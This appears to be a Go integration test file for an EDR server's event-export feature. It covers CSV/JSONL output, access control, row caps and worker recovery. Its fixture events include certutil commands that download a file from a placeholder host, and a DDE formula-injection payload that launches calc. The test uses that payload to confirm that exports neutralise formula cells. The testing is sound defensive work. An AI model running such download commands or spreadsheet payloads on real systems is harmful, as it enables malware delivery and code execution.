package integration

import (
	"context"
	"encoding/csv"
	"encoding/json"
	"errors"
	"io"
	"log/slog"
	"net"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/google/uuid"
	"github.com/prometheus/client_golang/prometheus"
	"github.com/stretchr/testify/require"
	"google.golang.org/grpc"
	"google.golang.org/grpc/codes"
	"google.golang.org/grpc/status"
	"google.golang.org/protobuf/types/known/timestamppb"

	am "github.com/duongbui234/edr-server-go/gen/edr/internalapi/agentmanagement/v1"
	es "github.com/duongbui234/edr-server-go/gen/edr/internalapi/eventsearch/v1"
	uplinkv1 "github.com/duongbui234/edr-server-go/gen/edr/lab/uplink/v1"
	"github.com/duongbui234/edr-server-go/internal/agentmanagement"
	"github.com/duongbui234/edr-server-go/internal/eventread"
	"github.com/duongbui234/edr-server-go/internal/eventsearch"
	"github.com/duongbui234/edr-server-go/internal/platform/audit"
	"github.com/duongbui234/edr-server-go/internal/platform/mtls"
)

// exportLab là một kho sự kiện thật cùng Event Search có database, đủ để tạo, chạy và
// tải một lượt xuất qua các RPC công khai.
type exportLab struct {
	*scanLab
	srv *eventsearch.Server
}

// newExportLab dựng lab và xoá mọi việc xuất của bài trước: worker nhận việc cũ nhất của
// bất kỳ ai, nên bài trước để lại việc dở thì bài này chạy nhầm việc đó.
func newExportLab(t *testing.T) *exportLab {
	t.Helper()
	lab := newScanLab(t)
	_, err := eventSearchRuntimeDB.ExecContext(t.Context(), `DELETE FROM export_job`)
	require.NoError(t, err)
	recorder := audit.New("event-search", slog.New(slog.NewTextHandler(io.Discard, nil)), prometheus.NewRegistry())
	srv, err := eventsearch.NewServer(lab.httpURL, lab.searchPassword, time.Now, 5*time.Second, eventSearchRuntimeDB, recorder)
	require.NoError(t, err)
	return &exportLab{scanLab: lab, srv: srv}
}

// at ghi một sự kiện tiến trình phát sinh ago trước hiện tại; edit đổi phần bài cần.
func (l *exportLab) at(t *testing.T, ago time.Duration, cmdLine string, edit ...func(*scanRow)) scanRow {
	t.Helper()
	moment := formatStoreTime(time.Now().UTC().Add(-ago))
	row := l.process(t, cmdLine, func(r *scanRow) {
		r.Time, r.ReceivedAt, r.IngestTime = moment, moment, moment
		for _, change := range edit {
			change(r)
		}
	})
	l.put(t, row)
	return row
}

// create tạo một lượt xuất 24 giờ gần nhất của actor.
func (l *exportLab) create(t *testing.T, actor *am.AdminActor, query, format string) (*es.ExportJob, error) {
	t.Helper()
	now := time.Now().Truncate(time.Millisecond) // Bộ lọc giờ chỉ nhận tới mili giây.
	out, err := l.srv.CreateExport(t.Context(), &es.CreateExportRequest{
		Actor: actor, Query: query, Format: format,
		From: timestamppb.New(now.Add(-24 * time.Hour)), To: timestamppb.New(now),
	})
	return out.GetJob(), err
}

// job trả lượt xuất id như actor thấy trong danh sách của mình.
func (l *exportLab) job(t *testing.T, actor *am.AdminActor, id string) *es.ExportJob {
	t.Helper()
	out, err := l.srv.ListExports(t.Context(), &es.ListExportsRequest{Actor: actor})
	require.NoError(t, err)
	for _, job := range out.GetItems() {
		if job.GetJobId() == id {
			return job
		}
	}
	t.Fatalf("không thấy việc %s", id)
	return nil
}

// downloadStream gom các phần của luồng DownloadExport.
type downloadStream struct {
	grpc.ServerStream
	ctx   context.Context
	parts []*es.DownloadExportResponse
}

// Context trả ctx của bài test.
func (s *downloadStream) Context() context.Context { return s.ctx }

// Send giữ một phần.
func (s *downloadStream) Send(part *es.DownloadExportResponse) error {
	s.parts = append(s.parts, part)
	return nil
}

// download tải tệp của việc id và trả nguyên nội dung.
func (l *exportLab) download(t *testing.T, actor *am.AdminActor, id string) (string, error) {
	t.Helper()
	stream := &downloadStream{ctx: t.Context()}
	if err := l.srv.DownloadExport(&es.DownloadExportRequest{Actor: actor, JobId: id}, stream); err != nil {
		require.Empty(t, stream.parts, "lỗi thì không phần nào được gửi")
		return "", err
	}
	require.NotEmpty(t, stream.parts)
	require.Equal(t, id, stream.parts[0].GetJob().GetJobId(), "phần đầu mang việc")
	var file strings.Builder
	for _, part := range stream.parts {
		require.LessOrEqual(t, len(part.GetData()), 256<<10)
		file.Write(part.GetData())
	}
	return file.String(), nil
}

// fixedHolds là hàm lấy phạm vi chặn luôn trả holds.
func fixedHolds(holds *am.GetUplinkHoldsResponse) func(context.Context) (eventread.Holds, error) {
	return func(context.Context) (eventread.Holds, error) { return eventread.NewHolds(holds, time.Now()) }
}

// run cho một bản worker làm tối đa một việc.
func (l *exportLab) run(t *testing.T, opts eventsearch.ExportOptions) bool {
	t.Helper()
	if opts.Holds == nil {
		opts.Holds = fixedHolds(noHolds())
	}
	worked, err := l.srv.NewExporter(opts).RunOne(t.Context())
	require.NoError(t, err)
	return worked
}

// csvRows đọc tệp CSV, kiểm BOM rồi trả các dòng, gồm cả dòng tiêu đề.
func csvRows(t *testing.T, file string) [][]string {
	t.Helper()
	body, ok := strings.CutPrefix(file, "\ufeff")
	require.True(t, ok, "tệp CSV phải mở đầu bằng BOM")
	rows, err := csv.NewReader(strings.NewReader(body)).ReadAll()
	require.NoError(t, err)
	return rows
}

func TestExportWritesWhatTheSearchFinds(t *testing.T) {
	lab := newExportLab(t)
	heldAgent, otherGroup := uuid.NewString(), uuid.NewString()
	actor := savedActor("an", "soc_analyst")
	actor.AllGroups, actor.GroupIds = false, []string{lab.group}
	older := lab.at(t, 3*time.Hour, `certutil -urlcache -f http://vi-du/b`)
	formula := lab.at(t, 2*time.Hour, `=certutil|' /C calc'!A0`)
	newer := lab.at(t, time.Hour, "certutil -decode a b\nhai dòng")
	lab.at(t, 90*time.Minute, `notepad.exe`)                                                          // Không khớp câu.
	held := lab.at(t, 30*time.Minute, `certutil bi-chan`, func(r *scanRow) { r.AgentID = heldAgent }) // Đang bị chặn.
	lab.at(t, 20*time.Minute, `certutil nhom-khac`, func(r *scanRow) { r.GroupID = otherGroup })      // Ngoài nhóm của actor.

	const query = `process.cmd_line="*certutil*"`
	job, err := lab.create(t, actor, query, "csv")
	require.NoError(t, err)
	require.Equal(t, "queued", job.GetState())
	require.Equal(t, query, job.GetQuery())
	require.Nil(t, job.GetExpiresAt())
	require.Equal(t, 1, exportAudits(t, actor, "events.export", job.GetJobId()))
	_, err = lab.download(t, actor, job.GetJobId())
	require.Equal(t, codes.FailedPrecondition, status.Code(err), "việc chưa xong thì chưa tải được")

	// Vào kho sau lúc tạo việc: không có trong tệp dù khớp câu và nằm trong khoảng giờ.
	lab.at(t, 10*time.Minute, `certutil den-muon`, func(r *scanRow) {
		r.IngestTime = formatStoreTime(time.Now().UTC().Add(2 * time.Second))
	})

	holds := &am.GetUplinkHoldsResponse{Complete: true, Holds: []*am.UplinkHold{{
		AgentId: held.AgentID, Stream: uplinkv1.Stream_STREAM_TELEMETRY, FirstSeq: 1, LastSeq: 1_000}}}
	require.True(t, lab.run(t, eventsearch.ExportOptions{Holds: fixedHolds(holds), Batch: 2}))

	done := lab.job(t, actor, job.GetJobId())
	require.Equal(t, "done", done.GetState())
	require.EqualValues(t, 3, done.GetRowCount())
	require.WithinDuration(t, time.Now().Add(24*time.Hour), done.GetExpiresAt().AsTime(), time.Minute)

	file, err := lab.download(t, actor, job.GetJobId())
	require.NoError(t, err)
	rows := csvRows(t, file)
	require.Equal(t, []string{"time", "received_at", "hostname", "agent_id", "class_uid", "activity_id", "status_id",
		"severity_id", "user_name", "src_ip", "dst_ip", "process_name", "process_path", "process_cmd_line", "file_path", "event_id"}, rows[0])
	require.Len(t, rows, 4)
	var ids, commands []string
	for _, row := range rows[1:] {
		ids, commands = append(ids, row[15]), append(commands, row[13])
		require.Equal(t, "1007", row[4])
		require.Equal(t, lab.agent, row[3])
		for _, moment := range row[:2] { // Giờ theo UTC, luôn đủ mili giây để sắp theo chữ được.
			_, err := time.Parse("2006-01-02T15:04:05.000Z", moment)
			require.NoError(t, err)
		}
	}
	require.Equal(t, []string{newer.EventID, formula.EventID, older.EventID}, ids, "mới nhất trước")
	require.Equal(t, `'=certutil|' /C calc'!A0`, commands[1], "ô công thức bị chặn")
	require.Equal(t, 1, exportAudits(t, actor, "events.export_download", job.GetJobId()))
	_, err = lab.download(t, actor, job.GetJobId())
	require.NoError(t, err)
	require.Equal(t, 2, exportAudits(t, actor, "events.export_download", job.GetJobId()), "mỗi lần tải một bản ghi")
}

func TestExportJSONLinesDropInternalFields(t *testing.T) {
	lab := newExportLab(t)
	actor := savedActor("an", "soc_analyst")
	lab.at(t, time.Hour, "", func(r *scanRow) {
		r.Raw = `{"class_uid":1007,"process":{"cmd_line":"whoami","noi_bo":"khong-ra"},"seq":7,"protobuf":"AAAA"}`
	})
	lab.at(t, 2*time.Hour, "", func(r *scanRow) { r.Raw = `{"class_uid":1007,"process":{"cmd_line":"hostname"}}` })
	job, err := lab.create(t, actor, "", "jsonl")
	require.NoError(t, err)
	require.True(t, lab.run(t, eventsearch.ExportOptions{}))

	file, err := lab.download(t, actor, job.GetJobId())
	require.NoError(t, err)
	lines := strings.Split(strings.TrimSuffix(file, "\n"), "\n")
	require.Len(t, lines, 2)
	require.JSONEq(t, `{"class_uid":1007,"process":{"cmd_line":"whoami"}}`, lines[0])
	require.JSONEq(t, `{"class_uid":1007,"process":{"cmd_line":"hostname"}}`, lines[1])
	require.True(t, json.Valid([]byte(lines[0])))

	// Câu không khớp gì: CSV vẫn có dòng tiêu đề, JSON Lines là tệp rỗng.
	for format, lineCount := range map[string]int{"csv": 1, "jsonl": 0} {
		empty, err := lab.create(t, actor, `process.cmd_line="*khong-co*"`, format)
		require.NoError(t, err)
		require.True(t, lab.run(t, eventsearch.ExportOptions{}))
		require.Equal(t, "done", lab.job(t, actor, empty.GetJobId()).GetState())
		file, err := lab.download(t, actor, empty.GetJobId())
		require.NoError(t, err)
		require.Equal(t, lineCount, strings.Count(file, "\n"), "%s: %q", format, file)
	}
}

func TestExportRefusesWhoAndWhatItShould(t *testing.T) {
	lab := newExportLab(t)
	an, binh := savedActor("an", "soc_analyst"), savedActor("binh", "administrator")
	viewer := savedActor("xem", "read_only")
	lab.at(t, time.Hour, "whoami")

	for name, tt := range map[string]struct {
		query, format, reason string
	}{
		"định dạng lạ": {query: "", format: "xlsx"},
		"câu sai":      {query: "khong_co=1", format: "csv", reason: "EVENT_QUERY_INVALID"},
		"câu đếm":      {query: "status_id = 2 | stats count by user.name", format: "csv", reason: "EVENT_QUERY_INVALID"},
	} {
		_, err := lab.create(t, an, tt.query, tt.format)
		require.Equal(t, codes.InvalidArgument, status.Code(err), name)
		if tt.reason != "" {
			requireReason(t, err, codes.InvalidArgument, tt.reason)
		}
	}
	_, err := lab.create(t, viewer, "", "csv")
	require.Equal(t, codes.PermissionDenied, status.Code(err))
	_, err = lab.srv.ListExports(t.Context(), &es.ListExportsRequest{Actor: viewer})
	require.Equal(t, codes.PermissionDenied, status.Code(err))

	job, err := lab.create(t, an, "", "csv")
	require.NoError(t, err)
	_, err = lab.create(t, an, "", "jsonl")
	requireReason(t, err, codes.AlreadyExists, "EXPORT_IN_PROGRESS")
	_, err = lab.create(t, binh, "", "csv")
	require.NoError(t, err, "mỗi người một việc, không phải cả hệ thống một việc")
	require.True(t, lab.run(t, eventsearch.ExportOptions{}))

	_, err = lab.download(t, binh, job.GetJobId())
	require.Equal(t, codes.NotFound, status.Code(err), "kể cả Administrator không tải được tệp của người khác")
	_, err = lab.download(t, an, uuid.NewString())
	require.Equal(t, codes.NotFound, status.Code(err))
	_, err = lab.download(t, viewer, job.GetJobId())
	require.Equal(t, codes.PermissionDenied, status.Code(err))

	// Quá 24 giờ: không tải được và không còn trong danh sách, kể cả trước lượt dọn.
	_, err = eventSearchOwnerDB.ExecContext(t.Context(), `UPDATE export_job SET expires_at = now() - interval '1 second' WHERE job_id = $1`, job.GetJobId())
	require.NoError(t, err)
	_, err = lab.download(t, an, job.GetJobId())
	require.Equal(t, codes.NotFound, status.Code(err))
	list, err := lab.srv.ListExports(t.Context(), &es.ListExportsRequest{Actor: an})
	require.NoError(t, err)
	require.Empty(t, list.GetItems())

	// Không có database thì không có xuất tệp.
	bare, err := eventsearch.NewServer(lab.httpURL, lab.searchPassword, time.Now, 5*time.Second, nil, nil)
	require.NoError(t, err)
	_, err = bare.CreateExport(t.Context(), &es.CreateExportRequest{Actor: an, Format: "csv"})
	require.Equal(t, codes.Unavailable, status.Code(err))
}

func TestExportStopsPastTheRowLimit(t *testing.T) {
	lab := newExportLab(t)
	actor := savedActor("an", "soc_analyst")
	for i := range 4 {
		lab.at(t, time.Duration(i+1)*time.Minute, "x.exe")
	}
	exact, err := lab.create(t, actor, "", "csv")
	require.NoError(t, err)
	require.True(t, lab.run(t, eventsearch.ExportOptions{MaxRows: 4, Batch: 3}))
	require.Equal(t, "done", lab.job(t, actor, exact.GetJobId()).GetState(), "đúng trần thì xuất xong")

	over, err := lab.create(t, actor, "", "csv")
	require.NoError(t, err)
	require.True(t, lab.run(t, eventsearch.ExportOptions{MaxRows: 3, Batch: 2}))
	failed := lab.job(t, actor, over.GetJobId())
	require.Equal(t, "failed", failed.GetState())
	require.Equal(t, "EXPORT_TOO_LARGE", failed.GetReason())
	require.NotNil(t, failed.GetExpiresAt())
	require.Zero(t, exportChunks(t, over.GetJobId()), "không còn mảnh tệp nào")
	_, err = lab.download(t, actor, over.GetJobId())
	require.Equal(t, codes.FailedPrecondition, status.Code(err))
}

func TestExportWaitsAndResumesWithoutRepeating(t *testing.T) {
	lab := newExportLab(t)
	actor := savedActor("an", "soc_analyst")
	var want []string
	for i := range 5 {
		want = append(want, lab.at(t, time.Duration(i+1)*time.Minute, "x.exe").EventID)
	}
	job, err := lab.create(t, actor, "", "csv")
	require.NoError(t, err)

	// Không hỏi được phạm vi chặn: việc chờ, không đọc gì.
	broken := func(context.Context) (eventread.Holds, error) {
		return eventread.Holds{}, errors.New("Agent Management không trả lời")
	}
	// wait chạy worker và đòi nó dừng lại chờ, kèm lỗi để Run ghi log.
	wait := func(opts eventsearch.ExportOptions) {
		finished, err := lab.srv.NewExporter(opts).RunOne(t.Context())
		require.ErrorContains(t, err, "Agent Management")
		require.False(t, finished)
	}
	wait(eventsearch.ExportOptions{Holds: broken})
	require.Equal(t, "running", lab.job(t, actor, job.GetJobId()).GetState())
	require.Zero(t, exportChunks(t, job.GetJobId()))

	// Được một lô rồi mới mất Agent Management: phần đã ghi còn, việc được trả lại.
	calls := 0
	once := func(ctx context.Context) (eventread.Holds, error) {
		if calls++; calls > 1 {
			return broken(ctx)
		}
		return fixedHolds(noHolds())(ctx)
	}
	wait(eventsearch.ExportOptions{Holds: once, Batch: 3})
	partial := lab.job(t, actor, job.GetJobId())
	require.Equal(t, "running", partial.GetState())
	require.Positive(t, partial.GetRowCount())
	require.Less(t, partial.GetRowCount(), int64(5))

	// Bản khác làm tiếp từ vị trí đã ghi: đủ và không lặp.
	require.True(t, lab.run(t, eventsearch.ExportOptions{Batch: 3}))
	require.Equal(t, "done", lab.job(t, actor, job.GetJobId()).GetState())
	file, err := lab.download(t, actor, job.GetJobId())
	require.NoError(t, err)
	var got []string
	for _, row := range csvRows(t, file)[1:] {
		got = append(got, row[15])
	}
	require.Equal(t, want, got)
}

func TestExportIsDoneByOneInstanceAtATime(t *testing.T) {
	lab := newExportLab(t)
	actor := savedActor("an", "soc_analyst")
	for i := range 3 {
		lab.at(t, time.Duration(i+1)*time.Minute, "x.exe")
	}
	job, err := lab.create(t, actor, "", "jsonl")
	require.NoError(t, err)

	reached, release := make(chan struct{}), make(chan struct{})
	slow := lab.srv.NewExporter(eventsearch.ExportOptions{Holds: func(ctx context.Context) (eventread.Holds, error) {
		close(reached)
		<-release
		return fixedHolds(noHolds())(ctx)
	}})
	first := make(chan error, 1)
	go func() {
		_, err := slow.RunOne(t.Context())
		first <- err
	}()
	<-reached

	require.False(t, lab.run(t, eventsearch.ExportOptions{}), "việc đang có bản giữ")
	// Bản giữ việc coi như đã chết: hạn giữ qua, bản khác nhận lại và làm xong.
	_, err = eventSearchOwnerDB.ExecContext(t.Context(), `UPDATE export_job SET claimed_until = now() - interval '1 second'`)
	require.NoError(t, err)
	require.True(t, lab.run(t, eventsearch.ExportOptions{}))
	close(release) // Bản cũ tỉnh lại: nó không được ghi đè lên việc đã xong.
	require.NoError(t, <-first)

	done := lab.job(t, actor, job.GetJobId())
	require.Equal(t, "done", done.GetState())
	require.EqualValues(t, 3, done.GetRowCount())
	require.Equal(t, 1, exportChunks(t, job.GetJobId()))
	file, err := lab.download(t, actor, job.GetJobId())
	require.NoError(t, err)
	require.Equal(t, 3, strings.Count(file, "\n"))
}

func TestExportGivesUpOnAJobThatKeepsKillingWorkers(t *testing.T) {
	lab := newExportLab(t)
	actor := savedActor("an", "soc_analyst")
	lab.at(t, time.Minute, "x.exe")
	job, err := lab.create(t, actor, "", "csv")
	require.NoError(t, err)
	abandon := func(takeovers int) { // Như một bản nhận việc rồi chết, không trả thẻ.
		_, err := eventSearchOwnerDB.ExecContext(t.Context(), `UPDATE export_job SET state = 'running', claim_id = $1,
			claimed_until = now() - interval '1 second', takeovers = $2 WHERE job_id = $3`, uuid.NewString(), takeovers, job.GetJobId())
		require.NoError(t, err)
	}
	abandon(3) // Lần nhận này là lần thứ tư.
	require.True(t, lab.run(t, eventsearch.ExportOptions{}))
	failed := lab.job(t, actor, job.GetJobId())
	require.Equal(t, "failed", failed.GetState())
	require.Equal(t, "EXPORT_UNAVAILABLE", failed.GetReason())
}

// exportAudits đếm bản ghi kiểm toán thành công của actor cho một lượt xuất.
func exportAudits(t *testing.T, actor *am.AdminActor, action, jobID string) int {
	t.Helper()
	var n int
	require.NoError(t, eventSearchOwnerDB.QueryRowContext(t.Context(), `
		SELECT count(*) FROM audit_events
		WHERE actor_id = $1 AND action = $2 AND object_id = $3 AND object_type = 'export' AND outcome = 'success'
		  AND details ? 'query' AND details ? 'from' AND details ? 'to' AND details ? 'format'
		  AND (action = 'events.export' OR details ? 'rows')`, // Lúc tạo chưa biết số sự kiện.
		actor.GetUserId(), action, jobID).Scan(&n))
	return n
}

// exportChunks đếm mảnh tệp còn giữ của một lượt xuất.
func exportChunks(t *testing.T, jobID string) int {
	t.Helper()
	var n int
	require.NoError(t, eventSearchRuntimeDB.QueryRowContext(t.Context(), `SELECT count(*) FROM export_chunk WHERE job_id = $1`, jobID).Scan(&n))
	return n
}

// Worker xuất tệp không đi kèm lời gọi nào của người dùng, nên Event Search tự hỏi Agent
// Management phạm vi đang bị chặn bằng cặp khoá client riêng. Cặp đó không gọi được gì
// khác.
func TestEventSearchClientPairOnlyReadsUplinkHolds(t *testing.T) {
	dir := t.TempDir()
	require.NoError(t, agentmanagement.ProvisionInternalCA(t.TempDir(), dir, time.Now()))
	load := func(service string, sub ...string) *mtls.Identity {
		t.Helper()
		from := filepath.Join(append([]string{dir, service}, sub...)...)
		identity, err := mtls.Load(filepath.Join(from, "ca.crt"), filepath.Join(from, "tls.crt"), filepath.Join(from, "tls.key"), service)
		require.NoError(t, err)
		return identity
	}
	listener, err := net.Listen("tcp", "127.0.0.1:0")
	require.NoError(t, err)
	server := agentmanagement.NewGRPCServer(sharedDB, nil, load(mtls.AgentManagement), agentmanagement.ServerOptions{Log: slog.New(slog.DiscardHandler)})
	served := make(chan error, 1)
	go func() { served <- server.Serve(listener) }()
	t.Cleanup(func() {
		server.Stop()
		require.NoError(t, <-served)
	})
	conn, err := load(mtls.EventSearch, mtls.ClientPairDir).Dial(listener.Addr().String(), mtls.AgentManagement)
	require.NoError(t, err)
	t.Cleanup(func() { require.NoError(t, conn.Close()) })
	client := am.NewAgentAdministrationServiceClient(conn)

	_, err = eventsearch.UplinkHolds(client, time.Now)(t.Context())
	require.NoError(t, err)
	_, err = client.ListMachines(t.Context(), &am.ListMachinesRequest{})
	require.Equal(t, codes.PermissionDenied, status.Code(err), "lỗi: %v", err)
}

// Trần thật của một tệp (Đ4): 100.000 sự kiện thì xuất đủ, thêm một sự kiện thì việc
// hỏng và không mảnh nào còn lại.
func TestExportAtTheRealRowLimit(t *testing.T) {
	lab := newExportLab(t)
	actor := savedActor("an", "soc_analyst")
	base := time.Now().UTC().Truncate(time.Second).Add(-2 * time.Hour)
	const limit, perInsert = 100_000, 20_000
	for from := 0; from < limit; from += perInsert {
		rows := make([]scanRow, 0, perInsert)
		for i := from; i < from+perInsert; i++ {
			at := formatStoreTime(base.Add(time.Duration(i) * time.Millisecond))
			rows = append(rows, lab.process(t, `certutil -urlcache -f http://vi-du/a.exe C:\Users\Public\a.exe`, func(r *scanRow) {
				r.Time, r.ReceivedAt, r.IngestTime = at, at, at
			}))
		}
		lab.put(t, rows...)
	}
	job, err := lab.create(t, actor, "", "csv")
	require.NoError(t, err)
	started := time.Now()
	require.True(t, lab.run(t, eventsearch.ExportOptions{}))
	t.Logf("xuất %d sự kiện trong %s", limit, time.Since(started))
	done := lab.job(t, actor, job.GetJobId())
	require.Equal(t, "done", done.GetState(), done.GetReason())
	require.EqualValues(t, limit, done.GetRowCount())
	file, err := lab.download(t, actor, job.GetJobId())
	require.NoError(t, err)
	rows := csvRows(t, file)
	require.Len(t, rows, limit+1)
	seen := make(map[string]bool, limit)
	for i, row := range rows[1:] {
		require.False(t, seen[row[15]], "dòng %d lặp sự kiện", i)
		seen[row[15]] = true
		if i > 0 {
			require.GreaterOrEqual(t, rows[i][0], row[0], "mới nhất trước")
		}
	}

	lab.at(t, time.Hour, "them mot")
	over, err := lab.create(t, actor, "", "csv")
	require.NoError(t, err)
	require.True(t, lab.run(t, eventsearch.ExportOptions{}))
	failed := lab.job(t, actor, over.GetJobId())
	require.Equal(t, "failed", failed.GetState())
	require.Equal(t, "EXPORT_TOO_LARGE", failed.GetReason())
	require.Zero(t, exportChunks(t, over.GetJobId()))
}
